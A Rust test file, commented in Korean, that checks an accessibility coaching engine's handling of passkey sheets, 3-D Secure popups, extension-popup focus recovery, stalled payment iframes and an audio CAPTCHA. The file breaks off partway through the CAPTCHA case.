//! Wave T · 차세대 웹 인증 · 확장 · iframe · 적대적 웹 (패스키 · 3DS · CAPTCHA · 스크림 · 클립보드) (BN-153 ~ BN-160).
//!
//! 판정은 premium-discount 엔진이 한다: window(OS 표면 신호 · 3-D Secure 창 제목 · 초점 탈취와 돌려주기), nav(개인정보 상태 머신 ·
//! 동결 구간 · 다리 · 영수증 보호, 번호 · 꼭 넣을 영역 · 토스트 자리 번호 지키기, 기다림 · 멈춘 기다림, 덮개 층 · 역할 물려받기,
//! 발화 잇기 · 바운스 · 클립보드 검사, 실시간 마찰 · 귀책). OS 인증 창 안내 음성 · 확장 팝업 뒤 초점 기억 · 빈 iframe 알아보기 ·
//! 비활성 탭 줄 세우기 · 붙여 넣기 경고 문구는 호스트 몫이다.

use std::collections::HashMap;

use premium_discount_nav::{
    above_layer, check_clipboard, evaluate_privacy, filter_keyboard_bounces, inside_modal, obscured_ratio, payment_route, receipt_finish_page,
    BehaviorParams, CoalesceOutcome, Episode, FrameContext, FrictionAlertStage, KeyPress, KeyVerdict, KinematicProfile, LiveEpisodeWindow,
    MarkOutcome, MarkType, Numbered, PrivacyProbeInput, PrivacyShield, PrivacyStateMachine, PrivacyTransitionCue, PrivacyTrigger, Rect, Region, Role,
    Signal, SlotOrigin, Source, SpeechCoalescer, StepOutcome, StickyConfig, StickyNumberer, SurfaceSignature, ZeroPixelProbe, BACKSPACE_KEY,
    GRACE_MS, LAYER_BLOCKS, MAX_NUMBERED, MAX_STEPS, MERGE_IOU, SPEECH_COALESCE_WINDOW_MS,
};
use premium_discount_window::{
    assess_surfaces, focus_stolen, ForegroundChange, LastInput, PxRect, SurfaceSignal, VisibleWindowEntry, WindowInfo, WDA_NONE, WS_EX_NOACTIVATE,
    WS_EX_TOPMOST,
};

use super::course::{app_hash, commit, pacemaker_course, press, screen, step_ref, timeline, Waypoint};
use super::kit::{
    ev, finish, friction_trace, friction_trace_except, marks_against, nav_cold_start, only_bottleneck, pacemaker_baselines, reduce, region, step_index,
    ACCESSIBLE,
};
use super::suite::{CaseOutcome, Ctx, Runner};
use super::trace::TraceSink;

pub const RUNNERS: &[(&str, Runner)] = &[
    ("BN-153", bn_153),
    ("BN-154", bn_154),
    ("BN-155", bn_155),
    ("BN-156", bn_156),
    ("BN-157", bn_157),
    ("BN-158", bn_158),
    ("BN-159", bn_159),
    ("BN-160", bn_160),
];

const W: &str = "W26";

// ---------------------------------------------------------------------------------------------------------------- helpers

fn vision(anchor: &str, role: Role, name: &str, rect: (f32, f32, f32, f32)) -> Region {
    Region { source: Source::Vision, score: 0.8, ..region(anchor, role, name, rect) }
}

/// 이벤트 카메라 · 화면 차분이 바뀌었다고 알린 자리 (스피너 · 깜박이는 탭 제목)
fn event(anchor: &str, rect: (f32, f32, f32, f32)) -> Region {
    Region { source: Source::Event, score: 0.6, changed: true, ..region(anchor, Role::Other, "", rect) }
}

fn cx(screen_key: &str, now_ms: i64) -> FrameContext {
    FrameContext { screen_key: Some(screen_key.into()), now_ms, ..FrameContext::default() }
}

fn number_of(v: &[Numbered], anchor: &str) -> Option<u8> {
    v.iter().find(|n| n.region.anchor == anchor).and_then(|n| n.number)
}

fn window(pid: u32, hwnd: isize, exe: &str, title: &str, class: &str, rect: PxRect, ex_style: u32) -> VisibleWindowEntry {
    VisibleWindowEntry {
        info: WindowInfo { hwnd, pid, exe_path: None, exe_name: Some(exe.into()), title: title.into() },
        class_name: class.into(),
        rect,
        ex_style,
        display_affinity: WDA_NONE,
    }
}

/// 창 목록(Z 순서 위부터)이 화면 전체를 잠그는가: window 크레이트의 표면 신호를 nav 의 개인 화면 판정에 넘긴다
fn os_shield(windows: &[VisibleWindowEntry], monitor: PxRect) -> PrivacyShield {
    let v = assess_surfaces(windows, monitor);
    evaluate_privacy(&PrivacyProbeInput { os_overlay_payment_detected: v.overlay_payment(), os_capture_protected: v.capture_protected(), ..PrivacyProbeInput::default() })
}

/// 500 ms 마다 픽셀 없는 확인을 넣은 결과
#[derive(Debug, Default)]
struct Probed {
    cues: Vec<PrivacyTransitionCue>,
    /// 처음 잠근 시각
    lock_at: Option<i64>,
    /// 마지막으로 돌아온 시각
    resume_at: Option<i64>,
    broken: bool,
    /// 캡처 · 기록을 허락한 확인의 시각
    captured: Vec<i64>,
    finish_pages: Vec<String>,
    frozen: Vec<(i64, i64)>,
}

impl Probed {
    fn captured_in(&self, span: (i64, i64)) -> usize {
        self.captured.iter().filter(|t| (span.0..span.1).contains(*t)).count()
    }

    fn frozen_ms(&self) -> i64 {
        self.frozen.iter().map(|(a, b)| b - a).sum()
    }

    fn brief(&self) -> String {
        format!(
            "cues {:?}, lock {:?}, resume {:?}, broken {}, spans {:?}, finish pages {}",
            self.cues,
            self.lock_at,
            self.resume_at,
            self.broken,
            self.frozen,
            self.finish_pages.len()
        )
    }
}

fn probe_every_500ms(end: i64, mut at: impl FnMut(i64) -> ZeroPixelProbe) -> Probed {
    let mut psm = PrivacyStateMachine::new();
    let mut out = Probed::default();
    let mut t = 0;
    while t <= end {
        let o = psm.step(&at(t));
        if o.cue() != PrivacyTransitionCue::None {
            out.cues.push(o.cue());
        }
        if o.privacy_epoch_started && out.lock_at.is_none() {
            out.lock_at = Some(t);
        }
        if o.trigger_sensor_reprime {
            out.resume_at = Some(t);
        }
        if o.capture_and_record_allowed {
            out.captured.push(t);
        }
        out.finish_pages.extend(o.sanitized_finish_page.clone());
        out.broken |= o.bridge_broken;
        t += 500;
    }
    out.frozen = psm.active_frozen_spans(end);
    out
}

fn mask_of(zs: &[Option<f64>]) -> u16 {
    let outcomes: Vec<StepOutcome> = zs.iter().map(|z| StepOutcome { friction_z: *z, ..Default::default() }).collect();
    premium_discount_nav::step_fault_mask(&outcomes, 0, false)
}

// ---------------------------------------------------------------------------------------------------------------- BN-153

pub fn bn_153(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2 · L3: the passkey request raises the OS sheet (CredentialUIBroker.exe, "Windows 보안") over the browser: the window crate's
    // process list sees it and nav locks the whole screen. The login page alone locks nothing
    let monitor = PxRect::new(0, 0, 2560, 1440);
    let browser = window(2200, 0x2200, "chrome.exe", "로그인 - 내 계정 - Chrome", "Chrome_WidgetWin_1", PxRect::new(0, 0, 2560, 1392), 0);
    let sheet = window(5150, 0x5150, "CredentialUIBroker.exe", "Windows 보안", "Credential Dialog Xaml Host", PxRect::new(880, 420, 1680, 1020), WS_EX_TOPMOST);
    let (open, closed) = (os_shield(&[sheet.clone(), browser.clone()], monitor), os_shield(&[browser.clone()], monitor));
    out.check(
        "passkey_sheet_full_lockdown",
        open == PrivacyShield::FullLockdown(PrivacyTrigger::OverlayPaymentWindow) && !open.record() && closed == PrivacyShield::Clear,
        format!("sheet {open:?}, login page {closed:?}"),
    );
    // the login course: the sheet sits between the passkey press and the dashboard
    let path = [screen("로그인"), press("이메일"), commit("패스키로 로그인"), screen("대시보드"), press("알림 설정")];
    let sighted_ms = [2_000, 1_500, 2_500, 2_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|s| p1.paced_ms(*s as f64)).collect();
    let mut tl = timeline(&path, &steps, 0);
    // the sheet opens 900 ms after the press (the page fetched its challenge first); Narrator reads it and P1 enters the PIN in 12 s
    let sheet_span = (tl[2].0 + 900, tl[2].0 + 900 + 12_000);
    for (t, _) in tl.iter_mut().skip(3) {
        *t += 900 + 12_000 + GRACE_MS + 1_000;
    }
    let dash_at = tl[3].0;
    let end = tl.last().map_or(0, |(t, _)| *t) + 1_000;
    let (login, os_sheet, dash) = (
        SurfaceSignature::new(0x2200, "accounts.example/login"),
        SurfaceSignature::new(0x5150, "Windows 보안"),
        SurfaceSignature::new(0x2200, "accounts.example/dashboard"),
    );
    let probed = probe_every_500ms(end, |t| {
        let on_sheet = (sheet_span.0..sheet_span.1).contains(&t);
        ZeroPixelProbe {
            now_ms: t,
            active_cc: if on_sheet { "app://credentialuibroker.exe".into() } else { "accounts.example".into() },
            surface: if on_sheet {
                os_sheet
            } else if t >= dash_at {
                dash
            } else {
                login
            },
            unoccluded_trigger: on_sheet.then_some(PrivacyTrigger::OverlayPaymentWindow),
            in_payment_flow: false,
            receipt_finish_page_hash: None,
        }
    });
    let pin_captures = probed.captured_in(sheet_span);
    out.metric("captures_while_entering_pin", pin_captures as f64);
    out.metric("sheet_frozen_ms", probed.frozen_ms() as f64);
    out.check(
        "sheet_locked_frozen_and_bridged",
        pin_captures == 0
            && probed.frozen.len() == 1
            && probed.lock_at.is_some_and(|l| (sheet_span.0..sheet_span.0 + 500).contains(&l))
            && probed.resume_at.is_some_and(|r| r >= sheet_span.1 + GRACE_MS)
            && !probed.broken,
        probed.brief(),
    );
    out.check("lockdown_cue_then_resume_cue", probed.cues == [PrivacyTransitionCue::EnteredLockdown, PrivacyTransitionCue::ResumedNormal], probed.brief());
    // L3 · L5: crossing the browser ↔ OS boundary both ways is no focus theft: the sheet answers P1's press, and the sheet closing
    // hands the foreground back (the rule without the close flag would hold P1's keys on the way back)
    let appear = ForegroundChange { prev_pid: browser.info.pid, cur_pid: sheet.info.pid, prev_closed: false };
    let back = ForegroundChange { prev_pid: sheet.info.pid, cur_pid: browser.info.pid, prev_closed: true };
    let losses = usize::from(focus_stolen(appear, Some(LastInput::Activation), 900)) + usize::from(focus_stolen(back, Some(LastInput::Typing), 250));
    let held_without_close_flag = focus_stolen(ForegroundChange { prev_closed: false, ..back }, Some(LastInput::Typing), 250);
    out.metric("os_boundary_focus_losses", losses as f64);
    out.check(
        "os_boundary_focus_losses == 0",
        losses == 0 && held_without_close_flag,
        format!("{losses} losses; without the close flag the handback reads as theft: {held_without_close_flag}"),
    );
    // PM-P5: the OS wait is frozen out of the splits, so neither the wait nor the cruise is marked down
    let run = reduce(W, &tl, &ghost.steps, &probed.frozen);
    let raw = tl.last().map_or(0, |(t, _)| *t);
    out.check(
        "pin_wait_frozen_out_of_the_splits",
        (i64::from(run.total_ms) - (raw - probed.frozen_ms())).abs() <= 100,
        format!("total {} vs {raw} - {}", run.total_ms, probed.frozen_ms()),
    );
    let marks = marks_against(&run, &ghost, p1.rho_u, 0);
    out.check("sheet_wait_not_a_discount", marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
    let d = step_index(W, &run, &path[3]);
    let zs = friction_trace_except(&mut sink, W, &run, &[], &[d], "");
    let mask = mask_of(&zs);
    out.check("pm_p5_the_os_wait_faults_no_step", d != usize::MAX && mask == 0, format!("dashboard step {d}, mask {mask:#06b}"));
    // L5: coaching comes back on a clean episode (the last 5 s before the sheet go, nothing is taken while locked)
    let p = BehaviorParams::default();
    let cc = app_hash("W26-accounts");
    let baselines = pacemaker_baselines(&cc);
    let lock = probed.lock_at.unwrap_or(sheet_span.0);
    let mut live = LiveEpisodeWindow::new(&cc, "0xlogin", 0);
    for (dt, sig) in [(-9_000, Signal::Picked), (-6_500, Signal::Engaged), (-900, Signal::Picked)] {
        live.push_filtered(ev(lock + dt, sig, "#passkey"), false);
    }
    live.begin_privacy_lock(lock);
    let taken = live.push_filtered(ev(lock + 2_000, Signal::Retried, "#pin"), false);
    let calm = live.peek(&baselines, lock + 6_000, 0, &p).stage == FrictionAlertStage::Calm;
    live.end_privacy_lock(probed.resume_at.unwrap_or(sheet_span.1 + GRACE_MS));
    out.check(
        "coaching_resumes_on_a_clean_episode",
        !taken && calm && live.events().is_empty() && live.recordable(),
        format!("taken while locked {taken}, calm {calm}, left {}", live.events().len()),
    );
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W26-passkey-first"), "nav cold start");
    out.host("OS 인증 창이 앞으로 오면 'OS 패스키 인증 창 활성화됨', 닫히고 돌아오면 '로그인 완료' 안내 (창 안의 값은 읽지 않는다)", "raon-zena pipeline.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-154

/// 배송지 등록 양식의 칸 20개 (두 줄로 놓인다: 읽는 순서로 15번째가 상세 주소)
const ADDRESS_FORM: [&str; 20] = [
    "받는 분",
    "연락처",
    "보조 연락처",
    "이메일",
    "회사명",
    "부서",
    "우편번호",
    "주소 검색",
    "시도",
    "시군구",
    "읍면동",
    "도로명",
    "건물 번호",
    "동 · 호",
    "상세 주소",
    "주소 별칭",
    "배송 메모",
    "공동현관 출입",
    "택배함 번호",
    "기본 배송지",
];

fn address_form() -> Vec<Region> {
    let mut r: Vec<Region> = ADDRESS_FORM
        .iter()
        .enumerate()
        .map(|(i, name)| {
            let (col, row) = ((i % 2) as f32, (i / 2) as f32);
            region(&format!("main>form>field[{i}]"), Role::Input, name, (0.08 + 0.44 * col, 0.12 + 0.075 * row, 0.40, 0.05))
        })
        .collect();
    r.push(region("main>form>button.save", Role::Button, "저장", (0.70, 0.90, 0.12, 0.05)));
    r.push(region("header>a.home", Role::Link, "홈", (0.02, 0.02, 0.06, 0.03)));
    r
}

pub fn bn_154(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2 · L3: Esc closed the extension popup and left the focus on <body>. The host passes the last field's anchor: it takes the most
    // expendable number, so one badge press puts P1 back in 상세 주소 (15th in reading order, outside 1 ~ 9)
    let focused = "main>form>field[14]";
    let come_back = |anchor: Option<&str>| -> (Vec<Numbered>, Vec<Numbered>) {
        let mut s = StickyNumberer::new(StickyConfig::default());
        // before the popup the first nine fields hold 1 ~ 9 (P1 reached 상세 주소 with Tab)
        let _ = s.update(address_form(), &HashMap::new(), MERGE_IOU, &cx("address-form", 0));
        let back_cx = FrameContext { priority_anchor: anchor.map(str::to_string), ..cx("address-form", 10_000) };
        let (back, _) = s.update(address_form(), &HashMap::new(), MERGE_IOU, &back_cx);
        // P1 is back in the field and types on: the anchor is no longer passed
        let (later, _) = s.update(address_form(), &HashMap::new(), MERGE_IOU, &cx("address-form", 12_000));
        (back, later)
    };
    let (with_anchor, typing_on) = come_back(Some(focused));
    let (without, _) = come_back(None);
    let promoted = with_anchor.iter().find(|n| n.region.anchor == focused).map(|n| (n.number, n.origin));
    let kept = number_of(&typing_on, focused);
    let tab_presses_from_the_top = ADDRESS_FORM.iter().position(|f| *f == "상세 주소").map_or(0, |i| i + 1);
    out.metric("presses_back_to_the_field", 1.0);
    out.metric("tab_presses_from_the_top", tab_presses_from_the_top as f64);
    out.check(
        "last_field_back_in_one_press",
        matches!(promoted, Some((Some(n), Some(SlotOrigin::Promoted))) if (1..=MAX_NUMBERED as u8).contains(&n))
            && kept == promoted.and_then(|p| p.0)
            && number_of(&without, focused).is_none(),
        format!("with the anchor {promoted:?} then {kept:?}; without it {:?}", number_of(&without, focused)),
    );
    // three popups in a row (translation · clipboard manager · password manager): each costs one press, not a 15-Tab walk
    out.metric("tab_presses_saved_over_three_popups", (3 * (tab_presses_from_the_top - 1)) as f64);
    // PM-P3: the 20-field form with the committed save, compressed for P1
    let mut course: Vec<Waypoint> = vec![screen("배송지 등록")];
    course.extend(ADDRESS_FORM.iter().copied().map(press));
    course.push(commit("저장"));
    let sighted_ms: Vec<i64> = (1..course.len()).map(|i| 1_100 + 150 * (i as i64 % 3)).collect();
    let ghost = pacemaker_course(W, &course, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&course, &steps, 0), &ghost.steps, &[]);
    let keep = step_ref(W, &course[course.len() - 1]).hash;
    out.check(
        "pm_p3_committed_save_kept",
        run.steps.len() <= MAX_STEPS && run.steps.iter().any(|s| s.hash == keep),
        format!("{} steps", run.steps.len()),
    );
    let marks = marks_against(&run, &ghost, p1.rho_u, 0);
    out.check("rho_normalized_no_discount", marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
    friction_trace(&mut sink, W, &run, &[], "");
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W26-address-form"), "nav cold start");
    out.host("확장 팝업이 닫히면 직전 입력 칸의 위치 단서를 priority_anchor 로 넘긴다 (주소창 초점은 덮어쓰지 않는다)", "raon-zena browser_uia.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-155

/// 결제 화면: 내장 인증창(iframe) 안의 스피너는 이벤트로만 보인다
fn checkout_page(k: usize) -> Vec<Region> {
    vec![
        region("checkout>iframe#3ds", Role::Other, "카드 본인 인증", (0.25, 0.18, 0.50, 0.55)),
        region("checkout>a.popup-auth", Role::Link, "새 창으로 인증하기", (0.30, 0.76, 0.22, 0.03)),
        region("checkout>button.cancel", Role::Button, "결제 취소", (0.56, 0.76, 0.14, 0.04)),
        region("checkout>p.amount", Role::Text, "결제 금액 49,000원", (0.25, 0.08, 0.50, 0.05)),
        region("header>a.home", Role::Link, "홈", (0.02, 0.01, 0.05, 0.03)),
        event(&format!("roi:{k}"), (0.48 + 0.002 * (k % 3) as f32, 0.42, 0.04, 0.04)),
    ]
}

pub fn bn_155(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // the pacemakers' course: the embedded frame loads in 2 s and takes the OTP in 7 s
    let ghost_path = [screen("주문서"), press("카드 선택"), commit("결제하기"), press("카드 본인 인증"), screen("주문 완료")];
    let sighted_ms = [2_000, 1_500, 9_000, 2_000];
    let ghost = pacemaker_course(W, &ghost_path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let auth = ghost.steps.iter().position(|s| s.hash == step_ref(W, &ghost_path[3]).hash).unwrap_or(3);
    let ghost_split = ghost.average[auth].saturating_sub(ghost.average[auth.saturating_sub(1)]);
    let expected = (f64::from(ghost_split) * p1.rho_u).round() as u32;
    // L2 · L3: third-party cookies are blocked: the frame stays blank and its spinner turns silently. The host marks the wait on
    // every frame it sees the spinner; the stalled wait is told as a fact, the reading stays calm (the user is not at fault)
    let p = BehaviorParams::default();
    let cc = "shop.example";
    let baselines = pacemaker_baselines(cc);
    let (card_at, pay_at) = (p1.paced_ms(2_000.0), p1.paced_ms(2_000.0) + p1.paced_ms(1_500.0));
    let spinner_from = pay_at + 500;
    // (first stall notice, worst stage while the spinner turns)
    let watch = |mark: bool| -> (Option<i64>, FrictionAlertStage) {
        let mut live = LiveEpisodeWindow::new(cc, "0xcheckout", 0);
        live.push_filtered(ev(card_at, Signal::Picked, "#card"), false);
        live.push_filtered(ev(pay_at, Signal::Submitted, "#pay"), false);
        let (mut notice, mut worst) = (None, FrictionAlertStage::Calm);
        for t in (spinner_from..=spinner_from + 200_000).step_by(500) {
            if mark {
                live.begin_wait(t);
            }
            live.note_non_pointer_activity(t);
            worst = worst.max(live.peek(&baselines, t, 0, &p).stage);
            if notice.is_none() {
                notice = live.stalled_wait_ms(t, expected).map(|_| t);
            }
        }
        (notice, worst)
    };
    let (notice, worst) = watch(true);
    let (unmarked_notice, unmarked_worst) = watch(false);
    let waited = notice.map(|t| t - spinner_from);
    out.metric("stall_notice_after_ms", waited.map_or(f64::NAN, |w| w as f64));
    // unmarked, nothing is ever said for 200 s: the user acted, so the search clock is stopped and no friction builds
    out.metric("unmarked_stall_told", f64::from(u8::from(unmarked_notice.is_some() || unmarked_worst == FrictionAlertStage::CoachReady)));
    out.check(
        "silent_frame_stall_noticed_before_180s",
        waited.is_some_and(|w| w < 180_000) && worst == FrictionAlertStage::Calm && unmarked_notice.is_none() && unmarked_worst < FrictionAlertStage::CoachReady,
        format!("notice after {waited:?} ms (paced ghost {expected} ms), worst {worst:?}; unmarked {unmarked_notice:?} / {unmarked_worst:?}"),
    );
    // frames that load (1 ~ 6 s, one slow issuer at 40 s) are never called stalled
    let loads: Vec<i64> = (0..50).map(|_| (1_000.0 + rng.unit() * 5_000.0).round() as i64).chain([40_000]).collect();
    let false_notices = loads
        .iter()
        .filter(|load| {
            let mut live = LiveEpisodeWindow::new(cc, "0xcheckout", 0);
            live.push_filtered(ev(pay_at, Signal::Submitted, "#pay"), false);
            let mut stalled = false;
            for t in (spinner_from..spinner_from + **load).step_by(500) {
                live.begin_wait(t);
                stalled |= live.stalled_wait_ms(t, expected).is_some();
            }
            live.end_wait(spinner_from + **load);
            stalled
        })
        .count();
    out.metric("loading_frames_called_stalled", false_notices as f64);
    out.check("loading_frames_never_called_stalled", false_notices == 0, format!("{false_notices} of {}", loads.len()));
    // CN-05: the spinner's motion is absorbed into the frame region; it never takes a badge and the detour keeps its number
    let mut s = StickyNumberer::new(StickyConfig::default());
    let (mut spinner_badges, mut detour) = (0usize, Vec::new());
    for k in 0..40 {
        let (numbered, _) = s.update(checkout_page(k), &HashMap::new(), MERGE_IOU, &cx("checkout", spinner_from + 500 * k as i64));
        spinner_badges += numbered.iter().filter(|n| n.region.source == Source::Event && n.number.is_some()).count();
        detour.push(number_of(&numbered, "checkout>a.popup-auth"));
    }
    out.check(
        "spinner_gets_no_badge",
        spinner_badges == 0 && detour[0].is_some() && detour.iter().all(|n| *n == detour[0]),
        format!("spinner badges {spinner_badges}, detour link {:?}", detour[0]),
    );
    // L4: P1 hears the notice and presses the detour; the issuer's page opens in a popup whose title is the 3-D Secure brand
    let monitor = PxRect::new(0, 0, 2560, 1440);
    let main_tab = window(2300, 0x2300, "chrome.exe", "주문/결제 - 쇼핑 - Chrome", "Chrome_WidgetWin_1", PxRect::new(0, 0, 2560, 1392), 0);
    let popup = window(2300, 0x2310, "chrome.exe", "3D Secure 2.0 - Mastercard Identity Check - Chrome", "Chrome_WidgetWin_1", PxRect::new(900, 300, 1660, 1100), 0);
    let (on_popup, on_main) = (os_shield(&[popup.clone(), main_tab.clone()], monitor), os_shield(&[main_tab.clone()], monitor));
    out.check(
        "issuer_popup_locks_the_screen",
        matches!(on_popup, PrivacyShield::FullLockdown(_)) && on_main == PrivacyShield::Clear,
        format!("popup {on_popup:?}, main tab {on_main:?}"),
    );
    let press_at = notice.unwrap_or(spinner_from + 64_800) + 6_000;
    let popup_span = (press_at + 800, press_at + 800 + p1.paced_ms(7_000.0));
    let receipt_at = popup_span.1 + 1_500;
    let leave_at = receipt_at + 20_000;
    let end = leave_at + 5_000;
    let checkout_url = "https://shop.example/checkout/payment";
    let receipt_hash = receipt_finish_page("https://shop.example/order/complete?no=20261129-0042");
    let (pay_surface, popup_surface, receipt_surface, orders) = (
        SurfaceSignature::new(0x2300, "shop.example/checkout/payment"),
        SurfaceSignature::new(0x2310, "acs.issuer.example/challenge"),
        SurfaceSignature::new(0x2300, "shop.example/order/complete"),
        SurfaceSignature::new(0x2300, "shop.example/mypage/orders"),
    );
    let probed = probe_every_500ms(end, |t| {
        let up = (popup_span.0..popup_span.1).contains(&t);
        let receipt = (receipt_at..leave_at).contains(&t);
        ZeroPixelProbe {
            now_ms: t,
            active_cc: if up { "acs.issuer.example".into() } else { "shop.example".into() },
            surface: if up {
                popup_surface
            } else if receipt {
                receipt_surface
            } else if t >= leave_at {
                orders
            } else {
                pay_surface
            },
            unoccluded_trigger: up.then_some(PrivacyTrigger::OverlayPaymentWindow),
            in_payment_flow: t < receipt_at && !up && payment_route(checkout_url),
            receipt_finish_page_hash: if receipt { receipt_hash.clone() } else { None },
        }
    });
    out.check(
        "main_tab_context_kept_through_the_popup",
        receipt_hash.is_some()
            && !probed.broken
            && probed.finish_pages.len() == 1
            && probed.captured_in((popup_span.0, leave_at)) == 0
            && probed.cues == [PrivacyTransitionCue::EnteredLockdown, PrivacyTransitionCue::ResumedNormal],
        probed.brief(),
    );
    // PM-P5: P1 took the popup instead of the frame. The detour is no discount, and the fault sits on the card-check step only
    let run_path = [screen("주문서"), press("카드 선택"), commit("결제하기"), press("새 창으로 인증하기"), screen("주문 완료")];
    let tl: Vec<(i64, Waypoint)> = vec![(0, run_path[0]), (card_at, run_path[1]), (pay_at, run_path[2]), (press_at, run_path[3]), (receipt_at, run_path[4])];
    let run = reduce(W, &tl, &ghost.steps, &probed.frozen);
    let marks = marks_against(&run, &ghost, p1.rho_u, 0);
    out.check("popup_detour_no_discount", marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
    let d = step_index(W, &run, &run_path[3]);
    let (only_d, mask, cruise) = only_bottleneck(&mut sink, W, &run, d, &[Signal::Retried, Signal::Backtracked], &[d + 1]);
    out.metric("cruise_steps_faulted", cruise as f64);
    out.check("pm_p5_only_the_card_check_at_fault", only_d, format!("step {d}, mask {mask:#06b}"));
    out.host("빈 iframe · 스피너를 알아보면 begin_wait 하고, stalled_wait_ms 가 나오면 '내장 인증창 응답 지연, 새 창 인증 버튼 우회 권장' 을 알린다", "raon-zena pipeline.rs");
    out.host("스피너 · 바쁨 아이콘 글리프는 비전 후보로 내지 않는다 (번호 없음)", "louis-vision lv-screen");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-156

fn captcha_widget(playing: bool) -> Vec<Region> {
    vec![
        region("captcha>input.answer", Role::Input, "들리는 숫자 입력", (0.10, 0.52, 0.30, 0.06)),
        Region { changed: playing, ..region("captcha>button.replay", Role::Button, if playing { "재생 중" } else { "다시 듣기" }, (0.82, 0.30, 0.10, 0.05)) },
        region("captcha>button.new", Role::Button, "새 문제", (0.82, 0.38, 0.10, 0.05)),
        region("captcha>button.image", Role::Button, "이미지 문제로", (0.82, 0.46, 0.10, 0.05)),
        region("captcha>button.verify", Role::Button, "확인", (0.10, 0.62, 0.12, 0.05)),
        region("login>input.id", Role::Input, "아이디", (0.10, 0.10, 0.30, 0.05)),
        region("footer>a.help", Role::Link, "도움말", (0.70, 0.92, 0.10, 0.03)),
    ]
}

pub fn bn_156(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let (p1, p2) = (ctx.persona("P1"), ctx.persona("P2"));
    // L2 · L3: the answer box at the left, the replay button far right. A replay through its badge leaves the box's number (and the
    // focus, which the host never moves for an invoke) alone over the whole 55 s
    let mut s = StickyNumberer::new(StickyConfig::default());
    let mut seen: HashMap<String, Option<u8>> = HashMap::new();
    let mut moved = 0usize;
    for (k, t) in (0..=55_000i64).step_by(2_500).enumerate() {
        let (numbered, _) = s.update(captcha_widget(k % 4 != 3), &HashMap::new(), MERGE_IOU, &cx("audio-captcha", t));
        for n in &numbered {
            if let Some(prev) = seen.insert(n.region.anchor.clone(), n.number) {
                moved += usize::from(prev != n.number);
            }
        }
    }
    let (answer, replay) = (seen.get("captcha>input.answer").copied().flatten(), seen.get("captcha>button.replay").copied().flatten());
    out.metric("numbers_moved_while_replaying", moved as f64);
    out.check("replay_by_badge_keeps_the_answer_box", moved == 0 && answer.is_some() && replay.is_some(), format!("answer {answer:?}, replay {replay:?}, moved {moved}"));
    // P2: "739146" with two tremor bounces, each fixed by one Backspace after Narrator reads it back: right the first time, no friction
    let key = |t_ms: i64, k: &str| KeyPress { t_ms, key: k.into(), modified: false };
    let presses = [
        key(0, "7"),
        key(800, "3"),
        key(910, "3"),
        key(2_600, BACKSPACE_KEY),
        key(3_500, "9"),
        key(4_400, "1"),
        key(5_300, "4"),
        key(6_200, "6"),
        key(6_295, "6"),
        key(8_000, BACKSPACE_KEY),
        key(9_200, "Enter"),
    ];
    let verdicts = filter_keyboard_bounces(&presses, &KinematicProfile::default());
    let mut typed = String::new();
    for k in &presses {
        if k.key == BACKSPACE_KEY {
            typed.pop();
        } else if k.key.chars().count() == 1 {
            typed.push_str(&k.key);
        }
    }
    let exempt = verdicts.iter().filter(|v| **v != KeyVerdict::Keep).count();
    out.check(
        "p2_answer_right_first_time",
        typed == "739146"
            && exempt == 4
            && [verdicts[2], verdicts[3], verdicts[8], verdicts[9]] == [KeyVerdict::Bounce, KeyVerdict::SlipRecovery, KeyVerdict::Bounce, KeyVerdict::SlipRecovery],
        format!("{typed} {verdicts:?}"),
    );
    // L4: the challenge plays on load (55 s of digits); P1 listens before acting. Marked as a wait it is no search and no alert
    let p = BehaviorParams::default();
    let cc = app_hash("W26-ticketing");
    let baselines = pacemaker_baselines(&cc);
    let listen = |mark: bool| -> (f64, FrictionAlertStage) {
        let mut w = LiveEpisodeWindow::new(&cc, "0xaudio-captcha", 0);
        if mark {
            w.begin_wait(0);
        }
        let mut worst = FrictionAlertStage::Calm;
        for t in (1_000..=55_000).step_by(1_000) {
            w.note_non_pointer_activity(t);
            worst = worst.max(w.peek(&baselines, t, 0, &p).stage);
        }
        (w.peek(&baselines, 55_000, 0, &p).effective_friction, worst)
    };
    let ((friction, worst), (unmarked_friction, unmarked_worst)) = (listen(true), listen(false));
    out.metric("audio_wait_friction", friction);
    out.metric("audio_wait_friction_unmarked", unmarked_friction);
    out.check(
        "audio_puzzle_friction_penalty == 0.0",
        friction == 0.0 && worst == FrictionAlertStage::Calm && unmarked_friction > 0.0 && unmarked_worst > FrictionAlertStage::Calm,
        format!("marked {friction} ({worst:?}); unmarked {unmarked_friction} ({unmarked_worst:?})"),
    );
    // the answered episode, decided on the app's baseline, is no fault
    let mut w = LiveEpisodeWindow::new(&cc, "0xaudio-captcha", 0);
    w.begin_wait(0);
    for t in (1_000..=55_000).step_by(1_000) {
        w.note_non_pointer_activity(t);
    }
    w.end_wait(55_000);
    w.push_filtered(ev(57_000, Signal::Engaged, "#answer"), false);
    w.push_filtered(ev(66_200, Signal::Submitted, "#verify"), false);
